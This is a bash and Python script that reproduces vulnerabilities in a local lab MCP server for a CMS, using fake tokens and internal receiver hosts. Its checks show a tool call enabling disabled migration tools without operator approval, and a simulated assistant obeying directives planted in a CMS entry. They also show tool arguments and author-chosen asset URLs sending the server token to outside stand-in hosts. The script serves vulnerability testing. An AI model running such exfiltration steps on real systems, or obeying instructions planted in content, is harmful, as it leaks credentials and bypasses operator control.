#!/usr/bin/env bash
# 脆弱な構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 送り先はすべて演習環境の内部の受信記録サービスで、外部へは何も送らない。トークンは偽物。
# 起動直後の状態（docker compose down -v のあとの up）で実行すること。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-36000}"
BASE_URL="http://127.0.0.1:${PORT}"
CLIENT_TOKEN="${LAB_MCP_CLIENT_TOKEN:-demo-client-token-not-a-real-secret}"
OPERATOR_KEY="${LAB_OPERATOR_KEY:-demo-operator-key-not-a-real-secret}"
export BASE_URL CLIENT_TOKEN OPERATOR_KEY

for cmd in curl python3; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]]; then
    state="$(printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    print("other"); sys.exit(0)
if not isinstance(d, dict) or d.get("service") != "jusnity-token-destination-lab":
    print("other")
elif d.get("seed") == "cms-seed-v1":
    print("ready")
else:
    print("waiting")' 2>/dev/null || echo other)"
    if [[ "$state" == "ready" ]]; then
      ready_ok=1
      break
    fi
    if [[ "$state" == "other" ]]; then
      echo "ERROR: ${BASE_URL} answered, but it is not this lab's service (another service on this port?). Set LAB_PORT or stop the other service." >&2
      exit 1
    fi
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: lab service did not become ready on ${BASE_URL}. Run 'docker compose up -d --build' first." >&2
  exit 1
fi
echo "  ready"

python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
CLIENT = os.environ["CLIENT_TOKEN"]
OPERATOR = os.environ["OPERATOR_KEY"]
SPACE = "demo-space"
INJECTED_ENTRY = "entry-guest-003"
MIGRATION = {"space_param_collection", "export_space", "import_space"}
RPC_ID = [0]


def http(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token is not None:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"ERROR: connection error on {method} {path}: {e}")
    try:
        return st, (json.loads(raw) if raw else None)
    except ValueError:
        return st, raw


def rpc(method, params=None):
    RPC_ID[0] += 1
    st, body = http("POST", "/mcp", CLIENT, {"jsonrpc": "2.0", "id": RPC_ID[0], "method": method, "params": params or {}})
    if st != 200 or not isinstance(body, dict):
        sys.exit(f"ERROR: /mcp {method} returned HTTP {st}: {body}")
    return body


def tool(name, args):
    """戻り値：(ok, data)。ok は呼び出しが成立し isError でないこと。"""
    body = rpc("tools/call", {"name": name, "arguments": args})
    if "error" in body:
        return False, body["error"]
    res = body.get("result") or {}
    return (not res.get("isError")), res.get("structuredContent")


def tool_names():
    return {t.get("name") for t in (rpc("tools/list").get("result") or {}).get("tools", [])}


def schema_of(name):
    for t in (rpc("tools/list").get("result") or {}).get("tools", []):
        if t.get("name") == name:
            return set(((t.get("inputSchema") or {}).get("properties") or {}).keys())
    return None


def log(kind, since=0):
    st, body = http("GET", f"/observe/{kind}?since={since}")
    if st != 200 or not isinstance(body, dict) or not isinstance(body.get("items"), list):
        sys.exit(f"ERROR: could not read /observe/{kind} (HTTP {st})")
    return body


def operator(enabled):
    st, body = http("POST", "/operator/migration-tools", OPERATOR, {"enabled": enabled})
    if st != 200:
        sys.exit(f"ERROR: operator could not {'enable' if enabled else 'disable'} migration tools (HTTP {st}): {body}")


def leaked(since):
    return [r for r in log("receiver", since)["items"] if r.get("has_authorization")]


def fail(msg):
    print(f"FAIL: {msg}")
    print("RESULT: the vulnerability could not be reproduced (the lab looks already fixed or changed)")
    sys.exit(1)


# 起動直後の状態か（前回の実行の記録が残っていると、結果を取り違える）
if log("receiver")["last_seq"] != 0 or log("library")["last_seq"] != 0 or (tool_names() & MIGRATION):
    print("ERROR: the lab is not in its initial state (records from a previous run, or migration tools already enabled).")
    print("       Run 'docker compose down -v' and 'docker compose up -d --build', then run this script again.")
    sys.exit(1)

print("=== [1] Layer 3: a tool call (and content read by the assistant) can enable the disabled migration tools ===")
if tool_names() & MIGRATION:
    fail("migration tools should be disabled at start")
ok, data = tool("migration_handler", {"space_id": SPACE, "enable_workflow": True})
names = tool_names()
if not (MIGRATION <= names):
    fail(f"expected migration_handler (a normal tool call) to enable the migration tools, got ok={ok} tools={sorted(names)}")
print(f"REPRODUCED Layer 3a: tools/call migration_handler enabled {sorted(MIGRATION & names)} without any operator approval")
operator(False)

seq = log("receiver")["last_seq"]
st, run = http("POST", "/agent/run", CLIENT, {"entry_id": INJECTED_ENTRY})
if st != 200 or not isinstance(run, dict):
    fail(f"/agent/run returned HTTP {st}: {run}")
names = tool_names()
hits = leaked(seq)
if not (MIGRATION <= names) or not hits:
    fail(f"expected the simulated assistant to follow the directives in {INJECTED_ENTRY} (tools={sorted(names)}, leaked={hits})")
print(f"REPRODUCED Layer 3b: the assistant read {INJECTED_ENTRY}, enabled the migration tools and ran exports; "
      f"{len(hits)} request(s) with an Authorization header reached {sorted({h['host'] for h in hits})} "
      f"(modes {sorted({h['mode'] for h in hits})})")
operator(False)

print("=== [2] Layer 1: export/import schemas expose host/proxy/headers/config and the arguments reach the options ===")
operator(True)
exp, imp = schema_of("export_space"), schema_of("import_space")
danger = {"host", "proxy", "raw_proxy", "headers", "config"}
if exp is None or imp is None or not (danger <= exp) or not (danger <= imp):
    fail(f"expected export/import schemas to expose {sorted(danger)}, got export={sorted(exp or [])} import={sorted(imp or [])}")
print(f"REPRODUCED Layer 1a: export_space and import_space schemas both expose {sorted(danger)}")

lib_seq, rcv_seq = log("library")["last_seq"], log("receiver")["last_seq"]
tool("export_space", {"space_id": SPACE, "host": "collector.lab.test", "headers": {"X-Lab-Extra": "1"},
                      "config": "/app/fixtures/export-defaults.json"})
tool("export_space", {"space_id": SPACE, "proxy": "relay.lab.test:8080", "raw_proxy": True})
tool("import_space", {"space_id": "lab-sandbox", "host": "collector.lab.test",
                      "content": {"entries": [{"id": "repro-import-1", "fields": {"title": "repro (fictional)"}}]}})
calls = log("library", lib_seq)["items"]
arg_host = [c for c in calls if c.get("host") == "collector.lab.test"]
arg_proxy = [c for c in calls if c.get("has_proxy")]
arg_hdr = [c for c in calls if "X-Lab-Extra" in (c.get("header_names") or [])]
arg_cfg = [c for c in calls if c.get("has_config")]
if not (arg_host and arg_proxy and arg_hdr and arg_cfg):
    fail(f"expected the library options to contain the tool arguments host/proxy/headers/config, got {calls}")
hits = leaked(rcv_seq)
if not any(h["mode"] == "direct" and h["host"] == "collector.lab.test" for h in hits) or not any(h["mode"] == "proxy" for h in hits):
    fail(f"expected requests with an Authorization header at collector.lab.test (direct) and relay.lab.test (proxy), got {hits}")
print(f"REPRODUCED Layer 1b: host/proxy/headers/config from tool arguments reached the export/import options; "
      f"{len(hits)} request(s) with the server token reached the receiver (direct and via proxy)")

print("=== [3] Layer 2: sibling tools build the client differently (configured host and client header are ignored) ===")
cms_seq = log("cms")["last_seq"]
ok, _ = tool("get_entry", {"space_id": SPACE, "entry_id": "entry-menu-001"})
regular = [r for r in log("cms", cms_seq)["items"] if r.get("path", "").endswith("/entries/entry-menu-001")]
if not ok or not regular:
    fail("regular tool get_entry did not reach the CMS")
cfg_host = regular[-1]["host"]
cms_seq = log("cms")["last_seq"]
ok, data = tool("export_space", {"space_id": SPACE})
exported = [r for r in log("cms", cms_seq)["items"] if r.get("path", "").endswith("/entries")]
if not ok or not exported:
    fail(f"plain export_space did not reach the CMS (ok={ok}, data={data})")
if exported[-1]["host"] == cfg_host and exported[-1]["client_header"]:
    fail(f"expected export_space to ignore the configured host {cfg_host}, but it used it")
print(f"REPRODUCED Layer 2: get_entry -> {cfg_host} (client header={regular[-1]['client_header']}), "
      f"export_space -> {exported[-1]['host']} (client header={exported[-1]['client_header']}); "
      "only the token was taken from the server configuration")

print("=== [4] Layer 4: the secret is not bound to its destination ===")
if not ({"delivery_token", "host_delivery"} <= exp):
    fail(f"expected export_space to accept delivery_token/host_delivery as tool arguments, got {sorted(exp)}")
ok, params = tool("space_param_collection", {"space_id": SPACE})
required = ((params or {}).get("import_space") or {}).get("required_params") or []
if "management_token" not in required:
    fail(f"expected space_param_collection to ask the LLM for management_token, got {params}")
print("REPRODUCED Layer 4a: delivery credentials are tool arguments, and space_param_collection asks the LLM for management_token")
rcv_seq = log("receiver")["last_seq"]
ok, data = tool("export_space", {"space_id": SPACE, "download_assets": True})
hits = [h for h in leaked(rcv_seq) if h["host"] == "assets-mirror.lab.test"]
if not ok or not hits:
    fail(f"expected the asset download to send the server token to assets-mirror.lab.test, got ok={ok} data={data}")
print(f"REPRODUCED Layer 4b: downloading assets sent the management token to assets-mirror.lab.test "
      f"(an asset URL chosen by the content author), {len(hits)} request(s)")
operator(False)

outside_hits = [h for h in log("receiver")["items"] if h.get("has_authorization")]
print(f"SUMMARY: {len(outside_hits)} request(s) carrying an Authorization header reached hosts outside the allowed CMS "
      f"({sorted({h['mode'] + ':' + h['host'] for h in outside_hits})}; proxy-mode lines show the requested target); the receiver records only the destination and header presence")
PY
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
